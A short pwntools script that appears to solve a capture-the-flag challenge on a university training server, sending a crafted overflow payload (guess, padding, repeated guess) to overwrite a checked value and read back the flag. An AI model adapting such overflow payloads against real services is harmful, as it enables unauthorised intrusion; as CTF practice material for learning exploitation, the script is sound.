from pwn import *

LINK = 'mustard.stt.rnl.tecnico.ulisboa.pt'
PORT = 25161

s = remote(LINK, PORT)

guess = b"a" * 0x8
padding = b"a" * 0x28
prize = guess
s.sendline(guess + padding + prize)

flag = s.recvuntil(b"}").decode()
print(f"Flag: {flag}")